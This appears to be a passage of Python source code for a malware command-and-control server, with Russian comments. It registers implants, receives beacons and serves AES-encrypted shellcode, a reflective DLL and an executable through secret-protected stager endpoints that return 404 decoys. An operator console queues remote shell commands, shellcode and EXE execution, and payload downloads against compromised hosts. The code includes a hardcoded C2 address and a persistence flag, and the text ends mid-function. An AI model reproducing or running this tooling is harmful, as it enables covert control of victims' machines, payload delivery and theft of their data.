from flask import Flask, request, Response, send_file
import json
import base64
import time
import sqlite3
import threading
import os
import logging
import uuid
import signal
import subprocess
import shutil

from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from werkzeug.serving import make_server

app = Flask(__name__)
DB_PATH = 'c2.db'
db_lock = threading.Lock()
KEY = b'\x4a\x7b\x2c\x9d'

STAGER_SECRET    = "my_super_secret_2024"
STAGER_TS_WINDOW = 7200
STAGER_FILE      = "payload.bin"
DLL_FILE         = "reflective.dll"
EXE_FILE         = "stage2.exe"
IMAGE_FILE       = "test.jpg"

CERT_FILE = "cert.pem"
KEY_FILE  = "key.pem"
USE_HTTPS = True

# Хост/порт, который уходит клиенту в stage_local
C2_HOST   = "192.168.0.104"
C2_PORT   = 9443

g_active_servers = []
g_builds = []

_beacon_stats = {}
_beacon_lock = threading.Lock()

class C:
    RESET   = '\033[0m'
    BOLD    = '\033[1m'
    RED     = '\033[31m'
    GREEN   = '\033[32m'
    YELLOW  = '\033[33m'
    BLUE    = '\033[34m'
    MAGENTA = '\033[35m'
    CYAN    = '\033[36m'
    WHITE   = '\033[37m'
    GREY    = '\033[90m'

def _cprint(color, prefix, msg):
    print(f'{color}{prefix}{C.RESET} {msg}')

def c_ok(msg):     _cprint(C.GREEN,  '[+]', msg)
def c_info(msg):   _cprint(C.CYAN,   '[*]', msg)
def c_warn(msg):   _cprint(C.YELLOW, '[!]', msg)
def c_err(msg):    _cprint(C.RED,    '[-]', msg)
def c_task(msg):   _cprint(C.MAGENTA,'[>]', msg)
def c_result(msg): _cprint(C.BLUE,   '[<]', msg)

def xor_data(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def encode_payload(data: dict) -> str:
    raw = json.dumps(data).encode('utf-8')
    return base64.b64encode(xor_data(raw, KEY)).decode('ascii')

def decode_payload(b64: str) -> dict:
    raw = xor_data(base64.b64decode(b64), KEY)
    return json.loads(raw.decode('utf-8'))

def db_connect():
    conn = sqlite3.connect(DB_PATH, timeout=10)
    conn.row_factory = sqlite3.Row
    return conn

def db_init():
    with db_connect() as conn:
        conn.executescript("""
            CREATE TABLE IF NOT EXISTS agents (
                id          TEXT PRIMARY KEY,
                info        TEXT,
                created     INTEGER,
                last_seen   INTEGER,
                ip          TEXT
            );
            CREATE TABLE IF NOT EXISTS tasks (
                id          INTEGER PRIMARY KEY AUTOINCREMENT,
                agent_id    TEXT,
                task        TEXT,
                created     INTEGER,
                delivered   INTEGER DEFAULT 0
            );
            CREATE TABLE IF NOT EXISTS results (
                id          INTEGER PRIMARY KEY AUTOINCREMENT,
                agent_id    TEXT,
                output      TEXT,
                ts          INTEGER
            );
            CREATE TABLE IF NOT EXISTS stagers (
                ip          TEXT PRIMARY KEY,
                first_seen  INTEGER
            );
            CREATE TABLE IF NOT EXISTS listeners (
                id          INTEGER PRIMARY KEY AUTOINCREMENT,
                name        TEXT,
                host        TEXT,
                port        INTEGER,
                status      TEXT DEFAULT 'active',
                created     INTEGER
            );
            CREATE INDEX IF NOT EXISTS idx_tasks_agent ON tasks(agent_id, delivered);
            CREATE INDEX IF NOT EXISTS idx_results_agent ON results(agent_id);
        """)

def db_agent_exists(agent_id: str) -> bool:
    with db_connect() as conn:
        row = conn.execute("SELECT 1 FROM agents WHERE id = ?", (agent_id,)).fetchone()
        return row is not None

def db_agent_create(agent_id: str, info: dict, ip: str):
    now = int(time.time())
    with db_lock, db_connect() as conn:
        conn.execute(
            "INSERT INTO agents (id, info, created, last_seen, ip) VALUES (?, ?, ?, ?, ?)",
            (agent_id, json.dumps(info or {}), now, now, ip)
        )

def db_agent_update(agent_id: str, info: dict = None, ip: str = None):
    now = int(time.time())
    with db_lock, db_connect() as conn:
        if info:
            row = conn.execute("SELECT info FROM agents WHERE id = ?", (agent_id,)).fetchone()
            old = {}
            if row and row['info']:
                try:
                    old = json.loads(row['info'])
                except Exception:
                    old = {}
            old.update(info)
            conn.execute(
                "UPDATE agents SET info = ?, last_seen = ?, ip = COALESCE(?, ip) WHERE id = ?",
                (json.dumps(old), now, ip, agent_id)
            )
        elif ip is not None:
            conn.execute("UPDATE agents SET last_seen = ?, ip = ? WHERE id = ?", (now, ip, agent_id))
        else:
            conn.execute("UPDATE agents SET last_seen = ? WHERE id = ?", (now, agent_id))

def db_agents_list() -> list:
    with db_connect() as conn:
        rows = conn.execute("SELECT * FROM agents ORDER BY last_seen DESC").fetchall()
        return [{
            'id':        r['id'],
            'info':      json.loads(r['info']) if r['info'] else {},
            'created':   r['created'],
            'last_seen': r['last_seen'],
            'ip':        r['ip'] if r['ip'] else '?'
        } for r in rows]

def db_agent_delete(agent_id: str) -> bool:
    with db_lock, db_connect() as conn:
        row = conn.execute("SELECT 1 FROM agents WHERE id = ?", (agent_id,)).fetchone()
        if not row:
            return False
        conn.execute("DELETE FROM agents WHERE id = ?", (agent_id,))
        conn.execute("DELETE FROM tasks WHERE agent_id = ?", (agent_id,))
        conn.execute("DELETE FROM results WHERE agent_id = ?", (agent_id,))
        return True

def db_agents_cleanup(max_age_sec: int = 86400) -> int:
    now = int(time.time())
    cutoff = now - max_age_sec
    with db_lock, db_connect() as conn:
        rows = conn.execute("SELECT id FROM agents WHERE last_seen < ?", (cutoff,)).fetchall()
        ids = [r['id'] for r in rows]
        if not ids:
            return 0
        placeholders = ','.join('?' * len(ids))
        conn.execute(f"DELETE FROM agents WHERE id IN ({placeholders})", ids)
        conn.execute(f"DELETE FROM tasks WHERE agent_id IN ({placeholders})", ids)
        conn.execute(f"DELETE FROM results WHERE agent_id IN ({placeholders})", ids)
        return len(ids)

def db_task_add(agent_id: str, task: dict):
    with db_lock, db_connect() as conn:
        conn.execute(
            "INSERT INTO tasks (agent_id, task, created) VALUES (?, ?, ?)",
            (agent_id, json.dumps(task), int(time.time()))
        )

def db_tasks_pop(agent_id: str) -> list:
    with db_lock, db_connect() as conn:
        rows = conn.execute(
            "SELECT id, task FROM tasks WHERE agent_id = ? AND delivered = 0",
            (agent_id,)
        ).fetchall()
        tasks = [json.loads(r['task']) for r in rows]
        if rows:
            ids = [r['id'] for r in rows]
            placeholders = ','.join('?' * len(ids))
            conn.execute(f"UPDATE tasks SET delivered = 1 WHERE id IN ({placeholders})", ids)
        return tasks

def db_agents_clear_all() -> int:
    with db_lock, db_connect() as conn:
        count = conn.execute("SELECT COUNT(*) FROM agents").fetchone()[0]
        conn.execute("DELETE FROM agents")
        conn.execute("DELETE FROM tasks")
        conn.execute("DELETE FROM results")
        conn.execute("DELETE FROM stagers")
        conn.execute("DELETE FROM listeners")
        return count

def db_result_add(agent_id: str, output: str):
    with db_lock, db_connect() as conn:
        conn.execute(
            "INSERT INTO results (agent_id, output, ts) VALUES (?, ?, ?)",
            (agent_id, output, int(time.time()))
        )

def db_results_get(agent_id: str) -> list:
    with db_connect() as conn:
        rows = conn.execute(
            "SELECT output, ts FROM results WHERE agent_id = ? ORDER BY ts",
            (agent_id,)
        ).fetchall()
        return [{'output': r['output'], 'ts': r['ts']} for r in rows]

def db_stager_exists(ip: str) -> bool:
    with db_connect() as conn:
        row = conn.execute("SELECT 1 FROM stagers WHERE ip = ?", (ip,)).fetchone()
        return row is not None

def db_stager_add(ip: str):
    with db_lock, db_connect() as conn:
        conn.execute("INSERT OR IGNORE INTO stagers (ip, first_seen) VALUES (?, ?)", (ip, int(time.time())))

def db_listener_add(name, host, port):
    with db_lock, db_connect() as conn:
        conn.execute(
            "INSERT INTO listeners (name, host, port, created) VALUES (?, ?, ?, ?)",
            (name, host, port, int(time.time()))
        )

def db_listeners_list():
    with db_connect() as conn:
        rows = conn.execute("SELECT * FROM listeners ORDER BY id").fetchall()
        return [dict(r) for r in rows]

def db_listener_update_status(listener_id, status):
    with db_lock, db_connect() as conn:
        conn.execute("UPDATE listeners SET status = ? WHERE id = ?", (status, listener_id))

def db_listeners_mark_all_stopped():
    with db_lock, db_connect() as conn:
        conn.execute("UPDATE listeners SET status = 'stopped'")


@app.route('/stage', methods=['POST'])
def stage():
    ip = request.remote_addr or '?'
    raw = request.get_data(as_text=True)
    try:
        data = decode_payload(raw)
    except Exception:
        c_warn(f'stage: decode failed from {ip}')
        return Response('Not Found', status=404, mimetype='text/html')

    if data.get('action') != 'stager':
        c_warn(f'stage: bad action from {ip}: {data.get("action")!r}')
        return Response('Not Found', status=404, mimetype='text/html')

    if STAGER_SECRET:
        if data.get('secret') != STAGER_SECRET:
            c_warn(f'stage: bad secret from {ip}')
            return Response('Not Found', status=404, mimetype='text/html')

    if STAGER_TS_WINDOW > 0:
        ts = data.get('ts', 0)
        try:
            ts = int(ts)
        except (TypeError, ValueError):
            ts = 0
        now = int(time.time())
        if abs(now - ts) > STAGER_TS_WINDOW:
            c_warn(f'stage: stale ts from {ip} (got {ts}, now {now}, window {STAGER_TS_WINDOW}s)')
            return Response('Not Found', status=404, mimetype='text/html')

    is_new = not db_stager_exists(ip)
    if is_new:
        db_stager_add(ip)
        c_ok(f'stage: NEW stager from {ip} → persistence=True')
    else:
        c_info(f'stage: known stager from {ip} → persistence=False')

    if not os.path.exists(STAGER_FILE):
        c_err(f'stage: file not found: {STAGER_FILE}')
        return Response('Not Found', status=404, mimetype='text/html')

    try:
        with open(STAGER_FILE, 'rb') as f:
            shellcode = f.read()
    except Exception as e:
        c_err(f'stage: read error: {e}')
        return Response('Not Found', status=404, mimetype='text/html')

    aes_key = os.urandom(32)
    aes_iv  = os.urandom(16)
    cipher  = AES.new(aes_key, AES.MODE_CBC, aes_iv)
    encrypted = cipher.encrypt(pad(shellcode, AES.block_size))

    key_b64  = base64.b64encode(aes_key).decode('ascii')
    iv_b64   = base64.b64encode(aes_iv).decode('ascii')
    blob_b64 = base64.b64encode(encrypted).decode('ascii')

    resp_data = {
        'action':      'stager',
        'ts':          int(time.time()),
        'key':         key_b64,
        'iv':          iv_b64,
        'blob':        blob_b64,
        'persistence': is_new
    }
    resp = encode_payload(resp_data)
    c_ok(f'stage OK from {ip} → sent {len(shellcode)} bytes AES (persistence={is_new})')
    return Response(resp, mimetype='text/html')


@app.route('/stage_dll', methods=['POST'])
def stage_dll():
    ip = request.remote_addr or '?'
    raw = request.get_data(as_text=True)
    try:
        data = decode_payload(raw)
    except Exception:
        c_warn(f'stage_dll: decode failed from {ip}')
        return Response('Not Found', status=404, mimetype='text/html')

    if data.get('action') != 'stager_dll':
        c_warn(f'stage_dll: bad action from {ip}: {data.get("action")!r}')
        return Response('Not Found', status=404, mimetype='text/html')

    if STAGER_SECRET:
        if data.get('secret') != STAGER_SECRET:
            c_warn(f'stage_dll: bad secret from {ip}')
            return Response('Not Found', status=404, mimetype='text/html')

    if STAGER_TS_WINDOW > 0:
        ts = data.get('ts', 0)
        try:
            ts = int(ts)
        except (TypeError, ValueError):
            ts = 0
        now = int(time.time())
        if abs(now - ts) > STAGER_TS_WINDOW:
            c_warn(f'stage_dll: stale ts from {ip} (got {ts}, now {now}, window {STAGER_TS_WINDOW}s)')
            return Response('Not Found', status=404, mimetype='text/html')

    if not os.path.exists(DLL_FILE):
        c_err(f'stage_dll: file not found: {DLL_FILE}')
        return Response('Not Found', status=404, mimetype='text/html')

    try:
        with open(DLL_FILE, 'rb') as f:
            dll_data = f.read()
    except Exception as e:
        c_err(f'stage_dll: read error: {e}')
        return Response('Not Found', status=404, mimetype='text/html')

    aes_key = os.urandom(32)
    aes_iv  = os.urandom(16)
    cipher  = AES.new(aes_key, AES.MODE_CBC, aes_iv)
    encrypted = cipher.encrypt(pad(dll_data, AES.block_size))

    key_b64  = base64.b64encode(aes_key).decode('ascii')
    iv_b64   = base64.b64encode(aes_iv).decode('ascii')
    blob_b64 = base64.b64encode(encrypted).decode('ascii')

    resp_data = {
        'action': 'stager_dll',
        'ts':     int(time.time()),
        'key':    key_b64,
        'iv':     iv_b64,
        'blob':   blob_b64,
    }
    resp = encode_payload(resp_data)
    c_ok(f'stage_dll OK from {ip} → sent {len(dll_data)} bytes AES ({DLL_FILE})')
    return Response(resp, mimetype='text/html')


@app.route('/stage_exe', methods=['POST'])
def stage_exe():
    ip = request.remote_addr or '?'
    raw = request.get_data(as_text=True)
    try:
        data = decode_payload(raw)
    except Exception as e:
        c_warn(f'stage_exe: decode failed from {ip} - {e}')
        return Response('Not Found', status=404, mimetype='text/html')

    if data.get('action') != 'stager_exe':
        c_warn(f'stage_exe: bad action from {ip}: {data.get("action")!r}')
        return Response('Not Found', status=404, mimetype='text/html')

    if STAGER_SECRET:
        if data.get('secret') != STAGER_SECRET:
            c_warn(f'stage_exe: bad secret from {ip}')
            return Response('Not Found', status=404, mimetype='text/html')

    if STAGER_TS_WINDOW > 0:
        ts = data.get('ts', 0)
        try:
            ts = int(ts)
        except (TypeError, ValueError):
            ts = 0
        now = int(time.time())
        if abs(now - ts) > STAGER_TS_WINDOW:
            c_warn(f'stage_exe: stale ts from {ip} (got {ts}, now {now}, window {STAGER_TS_WINDOW}s)')
            return Response('Not Found', status=404, mimetype='text/html')

    if not os.path.exists(EXE_FILE):
        c_err(f'stage_exe: file not found: {EXE_FILE}')
        return Response('Not Found', status=404, mimetype='text/html')

    try:
        with open(EXE_FILE, 'rb') as f:
            exe_data = f.read()
    except Exception as e:
        c_err(f'stage_exe: read error: {e}')
        return Response('Not Found', status=404, mimetype='text/html')

    aes_key = os.urandom(32)
    aes_iv  = os.urandom(16)
    cipher  = AES.new(aes_key, AES.MODE_CBC, aes_iv)
    encrypted = cipher.encrypt(pad(exe_data, AES.block_size))

    key_b64  = base64.b64encode(aes_key).decode('ascii')
    iv_b64   = base64.b64encode(aes_iv).decode('ascii')
    blob_b64 = base64.b64encode(encrypted).decode('ascii')

    resp_data = {
        'action': 'stager_exe',
        'ts':     int(time.time()),
        'key':    key_b64,
        'iv':     iv_b64,
        'blob':   blob_b64,
    }
    resp = encode_payload(resp_data)
    c_ok(f'stage_exe OK from {ip} → sent {len(exe_data)} bytes AES ({EXE_FILE})')
    return Response(resp, mimetype='text/html')


@app.route('/test.jpg', methods=['GET', 'POST'])
def get_image():
    ip = request.remote_addr or '?'
    if not os.path.exists(IMAGE_FILE):
        c_err(f'image: file not found: {IMAGE_FILE}')
        return Response('Not Found', status=404, mimetype='text/html')

    c_info(f'image: sent {IMAGE_FILE} to {ip}')
    return send_file(IMAGE_FILE, mimetype='image/jpeg')


@app.route('/', methods=['GET'])
def index():
    return '<html><body>It works!</body></html>'


def _extract_info(data: dict) -> dict:
    info = {}

    if data.get('ComputerName') is not None:
        info['host'] = data.get('ComputerName')
    if data.get('UserName') is not None:
        info['user'] = data.get('UserName')
    if data.get('IsAdministrator') is not None:
        info['admin'] = 1 if data.get('IsAdministrator') else 0
    if data.get('version') is not None:
        info['version'] = data.get('version')

    nested = data.get('info')
    if isinstance(nested, dict):
        if 'host' in nested:    info['host']    = nested['host']
        if 'user' in nested:    info['user']    = nested['user']
        if 'admin' in nested:   info['admin']   = 1 if nested['admin'] else 0
        if 'version' in nested: info['version'] = nested['version']
        if 'ComputerName' in nested and 'host' not in info:
            info['host'] = nested['ComputerName']
        if 'UserName' in nested and 'user' not in info:
            info['user'] = nested['UserName']
        if 'IsAdministrator' in nested and 'admin' not in info:
            info['admin'] = 1 if nested['IsAdministrator'] else 0

    return info


@app.route('/register', methods=['POST'])
def registration():
    raw = request.get_data(as_text=True)
    ip = request.remote_addr or '?'
    try:
        data = decode_payload(raw)
    except Exception:
        return Response('Not Found', status=404, mimetype='text/html')

    if data.get('action') != 'register':
        return Response('Not Found', status=404, mimetype='text/html')

    agent_id = data.get('id')
    if not agent_id:
        agent_id = str(uuid.uuid4())
        db_agent_create(agent_id, {}, ip)
        c_ok(f'Новый агент (generated): {C.BOLD}{agent_id}{C.RESET} from {ip}')
    elif not db_agent_exists(agent_id):
        db_agent_create(agent_id, {}, ip)
        c_ok(f'Новый агент (from agent): {C.BOLD}{agent_id}{C.RESET} from {ip}')
    else:
        c_info(f'Переподключился: {agent_id} from {ip}')

    info_data = _extract_info(data)
    if info_data:
        db_agent_update(agent_id, info_data, ip)
        c_info(f'  info: host={info_data.get("host","?")} '
               f'user={info_data.get("user","?")} '
               f'admin={info_data.get("admin",0)} '
               f'ver={info_data.get("version","?")}')
    else:
        db_agent_update(agent_id, None, ip)
        c_warn('  info пустой — агент не прислал данные о системе')

    resp = encode_payload({
        'status': 'ok',
        'id':     agent_id,
        'config': {
            'beacon_interval_ms': 60000,
            'jitter_percent':     20,
        }
    })
    return Response(resp, mimetype='text/html')


@app.route('/beacon', methods=['POST'])
def beacon():
    raw = request.get_data(as_text=True)
    ip = request.remote_addr or '?'
    try:
        data = decode_payload(raw)
    except Exception:
        return Response('Not Found', status=404, mimetype='text/html')

    agent_id = data.get('id')
    if not agent_id or not db_agent_exists(agent_id):
        resp = encode_payload({'status': 'unknown'})
        return Response(resp, mimetype='text/html')

    db_agent_update(agent_id, None, ip)
    tasks = db_tasks_pop(agent_id)

    if tasks:
        c_task(f'tasks  {agent_id[:8]}...  from {ip}  @ {time.strftime("%H:%M:%S")}')
        for t in tasks:
            if 'shell' in t:
                sh = t.get('shell', '')
                if isinstance(sh, dict):
                    act = sh.get('action', '?')
                    dat = sh.get('data', '')
                    line = f'    {C.YELLOW}└─ shell:{C.RESET} {act}'
                    if dat:
                        line += f' {dat[:60]}'
                    print(line)
                elif sh:
                    print(f'    {C.YELLOW}└─ shell:{C.RESET} {sh[:60]}')
                else:
                    print(f'    {C.YELLOW}└─ shell (no cmd){C.RESET}')
            elif 'shellcode' in t:
                sc = t['shellcode']
                if isinstance(sc, dict):
                    blob_len = len(sc.get('blob', ''))
                    print(f'    {C.YELLOW}└─ shellcode:{C.RESET} {blob_len} chars (AES)')
                else:
                    print(f'    {C.RED}└─ shellcode: invalid format{C.RESET}')
            elif 'stage_url' in t:
                su = t['stage_url']
                if isinstance(su, dict):
                    print(f'    {C.YELLOW}└─ stage_url:{C.RESET} {su.get("url","?")}')
                else:
                    print(f'    {C.RED}└─ stage_url: invalid format{C.RESET}')
            elif 'exit' in t:
                print(f'    {C.RED}└─ exit{C.RESET}')

    resp = encode_payload({'tasks': tasks})
    return Response(resp, mimetype='text/html')


@app.route('/result', methods=['POST'])
def result():
    raw = request.get_data(as_text=True)
    try:
        data = decode_payload(raw)
    except Exception:
        return Response('Not Found', status=404, mimetype='text/html')

    agent_id = data.get('id')
    if not agent_id or not db_agent_exists(agent_id):
        resp = encode_payload({'status': 'unknown'})
        return Response(resp, mimetype='text/html')

    output = data.get('output', '')
    db_result_add(agent_id, output)
    preview = output[:80] if isinstance(output, str) else repr(output)
    c_result(f'{agent_id[:8]}...: {C.WHITE}{preview}{C.RESET}')
    resp = encode_payload({'status': 'ok'})
    return Response(resp, mimetype='text/html')


def find_agent_by_prefix(prefix: str):
    if len(prefix) >= 36:
        return prefix
    agents = db_agents_list()
    matches = [a for a in agents if a['id'].startswith(prefix)]
    if len(matches) == 1:
        return matches[0]['id']
    return None


def run_listener(h, p, n, listener_id):
    try:
        if USE_HTTPS:
            srv = make_server(h, p, app, threaded=True,
                              ssl_context=(CERT_FILE, KEY_FILE))
            c_ok(f'Листенер "{n}" запущен на https://{h}:{p}')
        else:
            srv = make_server(h, p, app, threaded=True)
            c_ok(f'Листенер "{n}" запущен на http://{h}:{p}')
        db_listener_update_status(listener_id, 'active')
        srv.serve_forever()
    except Exception as e:
        c_err(f'Листенер "{n}" (порт {p}) упал: {e}')
        db_listener_update_status(listener_id, 'stopped')


def restore_listeners():
    listeners = db_listeners_list()
    if not listeners:
        c_info('Листенеров в БД нет — восстанавливать нечего')
        return

    db_listeners_mark_all_stopped()

    for l in listeners:
        lid, name, host, port = l['id'], l['name'], l['host'], l['port']
        threading.Thread(
            target=run_listener,
            args=(host, port, name, lid),
            daemon=True
        ).start()

    c_ok(f'Восстановление листенеров запущено: {len(listeners)} шт.')


def _print_agent_row(a):
    age  = int(time.time()) - a['last_seen']
    info = a['info'] or {}
    host = info.get('host', '?')
    user = info.get('user', '?')
    adm  = int(info.get('admin', 0))
    ver  = info.get('version', '?')

    color = C.GREEN if age < 60 else (C.YELLOW if age < 300 else C.RED)
    adm_str = 'YES' if adm else 'no'

    host_s = str(host)[:20].ljust(20)
    user_s = str(user)[:18].ljust(18)
    ver_s  = str(ver)[:14].ljust(14)

    print(f'  {C.CYAN}{a["id"]}{C.RESET} '
          f'{C.WHITE}{a["ip"]:<16}{C.RESET} '
          f'{C.WHITE}{host_s}{C.RESET} '
          f'{C.WHITE}{user_s}{C.RESET} '
          f'{C.RED if adm else C.GREY}{adm_str:<5}{C.RESET} '
          f'{C.GREY}{ver_s}{C.RESET} '
          f'{color}{age:>5}s{C.RESET}')


def operator_console():
    global g_active_servers, g_builds

    while True:
        try:
            cmd = input(f'{C.BOLD}{C.CYAN}C2>{C.RESET} ').strip()
        except (EOFError, KeyboardInterrupt):
            print()
            continue

        if not cmd:
            continue

        if cmd in ('exit', 'quit', 'q'):
            print(f'{C.YELLOW}[*] Bye.{C.RESET}')
            os._exit(0)

        elif cmd == 'list':
            agents = db_agents_list()
            if not agents:
                c_warn('нет агентов')
                continue
            print(f'  {C.BOLD}{C.WHITE}{"ID":<38} {"IP":<16} {"HOST":<20} {"USER":<18} {"ADMIN":<5} {"VER":<14} {"AGE":>6}{C.RESET}')
            print(f'  {C.GREY}{"-"*130}{C.RESET}')
            for a in agents:
                _print_agent_row(a)

        elif cmd == 'shell':
            # старт шелла для всех агентов
            agents = db_agents_list()
            if not agents:
                c_warn('нет агентов')
                continue
            for a in agents:
                db_task_add(a['id'], {'shell': {'action': 'start'}})
            c_task(f'Shell start поставлен для {len(agents)} агент(ов)')

        elif cmd.startswith('shell start '):
            aid_arg = cmd.split(' ', 2)[2].strip()
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            db_task_add(aid, {'shell': {'action': 'start'}})
            c_task(f'Shell start поставлен для {aid[:8]}...')

        elif cmd.startswith('shell read '):
            aid_arg = cmd.split(' ', 2)[2].strip()
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            db_task_add(aid, {'shell': {'action': 'read'}})
            c_task(f'Shell read поставлен для {aid[:8]}...')

        elif cmd.startswith('shell stop '):
            aid_arg = cmd.split(' ', 2)[2].strip()
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            db_task_add(aid, {'shell': {'action': 'stop'}})
            c_task(f'Shell stop поставлен для {aid[:8]}...')

        elif cmd.startswith('shell exec '):
            parts = cmd.split(' ', 3)
            if len(parts) < 4:
                c_warn('usage: shell exec <id> <command>')
                continue
            aid_arg, command = parts[2], parts[3]
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            db_task_add(aid, {'shell': {'action': 'exec', 'data': command}})
            c_task(f'Shell exec поставлен для {aid[:8]}... ({C.YELLOW}{command}{C.RESET})')

        elif cmd.startswith('shell '):
            # shortcut: shell <id> = start
            aid_arg = cmd.split(' ', 1)[1].strip()
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            db_task_add(aid, {'shell': {'action': 'start'}})
            c_task(f'Shell start поставлен для {aid[:8]}...')

        elif cmd.startswith('task '):
            # alias exec: task <id> <command>
            parts = cmd.split(' ', 2)
            if len(parts) != 3:
                c_warn('usage: task <id> <command>')
                continue
            aid_arg, command = parts[1], parts[2]
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            db_task_add(aid, {'shell': {'action': 'exec', 'data': command}})
            c_task(f'Shell exec поставлен для {aid[:8]}... ({C.YELLOW}{command}{C.RESET})')

        elif cmd.startswith('shellcode '):
            parts = cmd.split(' ', 2)
            if len(parts) < 3:
                c_warn('usage: shellcode <id> <file.bin>')
                continue
            aid_arg = parts[1]
            sc_file = parts[2]
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            if not db_agent_exists(aid):
                c_err(f'неизвестный агент: {aid}')
                continue
            if not os.path.exists(sc_file):
                c_err(f'файл не найден: {sc_file}')
                continue
            try:
                with open(sc_file, 'rb') as f:
                    shellcode = f.read()
                aes_key = os.urandom(32)
                aes_iv  = os.urandom(16)
                cipher = AES.new(aes_key, AES.MODE_CBC, aes_iv)
                encrypted = cipher.encrypt(pad(shellcode, AES.block_size))
                key_b64  = base64.b64encode(aes_key).decode('ascii')
                iv_b64   = base64.b64encode(aes_iv).decode('ascii')
                blob_b64 = base64.b64encode(encrypted).decode('ascii')
                db_task_add(aid, {
                    'shellcode': {
                        'key':  key_b64,
                        'iv':   iv_b64,
                        'blob': blob_b64,
                    }
                })
                c_task(f'Shellcode-задача поставлена для {aid[:8]}...')
                print(f'    {C.GREY}file: {sc_file} ({len(shellcode)} bytes){C.RESET}')
                print(f'    {C.GREY}encrypted: {len(encrypted)} bytes{C.RESET}')
            except Exception as e:
                c_err(f'ошибка: {e}')

        elif cmd.startswith('exec '):
            parts = cmd.split(' ', 2)
            if len(parts) < 3:
                c_warn('usage: exec <id> <file.exe>')
                continue
            aid_arg = parts[1]
            exe_file = parts[2]
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            if not db_agent_exists(aid):
                c_err(f'неизвестный агент: {aid}')
                continue
            if not os.path.exists(exe_file):
                c_err(f'файл не найден: {exe_file}')
                continue
            try:
                with open(exe_file, 'rb') as f:
                    exe_data = f.read()
            except Exception as e:
                c_err(f'ошибка чтения: {e}')
                continue
            if len(exe_data) < 0x40:
                c_err('файл слишком мал (не PE?)')
                continue
            if exe_data[:2] != b'MZ':
                c_warn('файл не начинается с MZ — возможно, не PE')

            try:
                aes_key = os.urandom(32)
                aes_iv  = os.urandom(16)
                cipher = AES.new(aes_key, AES.MODE_CBC, aes_iv)
                encrypted = cipher.encrypt(pad(exe_data, AES.block_size))
                key_b64  = base64.b64encode(aes_key).decode('ascii')
                iv_b64   = base64.b64encode(aes_iv).decode('ascii')
                blob_b64 = base64.b64encode(encrypted).decode('ascii')
                db_task_add(aid, {
                    'shellcode': {
                        'key':  key_b64,
                        'iv':   iv_b64,
                        'blob': blob_b64,
                    }
                })
                c_task(f'EXE-задача поставлена для {aid[:8]}...')
                print(f'    {C.GREY}file: {exe_file} ({len(exe_data)} bytes){C.RESET}')
                print(f'    {C.GREY}encrypted: {len(encrypted)} bytes{C.RESET}')
            except Exception as e:
                c_err(f'ошибка: {e}')

        elif cmd.startswith('stage_url '):
            parts = cmd.split(' ', 2)
            if len(parts) < 3:
                c_warn('usage: stage_url <id> <url>')
                continue
            aid_arg = parts[1]
            url = parts[2].strip()
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            if not db_agent_exists(aid):
                c_err(f'неизвестный агент: {aid}')
                continue
            if not (url.startswith('http://') or url.startswith('https://')):
                c_warn('URL должен начинаться с http:// или https://')
                continue
            db_task_add(aid, {
                'stage_url': {
                    'url': url,
                }
            })
            c_task(f'Stage-URL задача поставлена для {aid[:8]}...')
            print(f'    {C.GREY}url: {url}{C.RESET}')

        elif cmd.startswith('stage_local '):
            parts = cmd.split(' ', 2)
            if len(parts) < 3:
                c_warn('usage: stage_local <id> <file.jpg>')
                continue
            aid_arg = parts[1]
            img_file = parts[2]
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            if not db_agent_exists(aid):
                c_err(f'неизвестный агент: {aid}')
                continue
            if not os.path.exists(img_file):
                c_err(f'файл не найден: {img_file}')
                continue
            try:
                shutil.copyfile(img_file, IMAGE_FILE)
            except Exception as e:
                c_err(f'ошибка копирования: {e}')
                continue

            scheme = 'https' if USE_HTTPS else 'http'
            port   = C2_PORT if USE_HTTPS else 8081
            url    = f'{scheme}://{C2_HOST}:{port}/test.jpg'

            db_task_add(aid, {
                'stage_url': {
                    'url': url,
                }
            })
            c_task(f'Stage-LOCAL задача поставлена для {aid[:8]}...')
            print(f'    {C.GREY}file: {img_file} -> {IMAGE_FILE}{C.RESET}')
            print(f'    {C.GREY}url:  {url}{C.RESET}')

        elif cmd.startswith('exit '):
            aid_arg = cmd.split(' ', 1)[1].strip()
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            if not db_agent_exists(aid):
                c_err(f'неизвестный агент: {aid}')
                continue
            db_task_add(aid, {'exit': ''})
            c_task(f'Exit-задача поставлена для {aid[:8]}...')

        elif cmd.startswith('results '):
            aid_arg = cmd.split(' ', 1)[1]
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            agent = next((a for a in db_agents_list() if a['id'] == aid), None)
            if agent:
                info = agent['info'] or {}
                print(f'  {C.GREY}host={info.get("host","?")} '
                      f'user={info.get("user","?")} '
                      f'admin={info.get("admin",0)} '
                      f'ver={info.get("version","?")}{C.RESET}')
            results = db_results_get(aid)
            if not results:
                c_warn('нет результатов')
                continue
            for r in results:
                ts = time.strftime('%H:%M:%S', time.localtime(r['ts']))
                print(f'  {C.GREY}[{ts}]{C.RESET} {r["output"]}')

        elif cmd.startswith('info '):
            aid_arg = cmd.split(' ', 1)[1]
            aid = find_agent_by_prefix(aid_arg)
            if not aid:
                c_err(f'агент не найден: {aid_arg}')
                continue
            agent = next((a for a in db_agents_list() if a['id'] == aid), None)
            if not agent:
                c_err(f'неизвестный агент: {aid}')
                continue
            info = agent['info'] or {}
